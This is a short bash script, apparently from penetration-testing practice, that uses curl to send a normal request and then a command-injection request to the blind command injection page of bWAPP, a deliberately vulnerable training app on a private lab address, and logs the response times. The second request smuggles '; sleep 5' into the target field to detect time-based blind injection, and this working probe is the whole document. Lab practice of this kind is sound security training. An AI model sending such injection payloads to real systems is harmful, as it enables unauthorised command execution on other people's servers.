#!/bin/bash
echo -n "normal=" > /home/kali/timing.txt
/usr/bin/curl -s -o /dev/null -w "%{time_total}\n" -b /tmp/bwapp.cookie -d target=127.0.0.1 -d form=submit http://192.168.56.103/bWAPP/commandi_blind.php >> /home/kali/timing.txt
echo -n "sleep=" >> /home/kali/timing.txt
/usr/bin/curl -s -o /dev/null -w "%{time_total}\n" -b /tmp/bwapp.cookie -d target=127.0.0.1%3B%20sleep%205 -d form=submit http://192.168.56.103/bWAPP/commandi_blind.php >> /home/kali/timing.txt
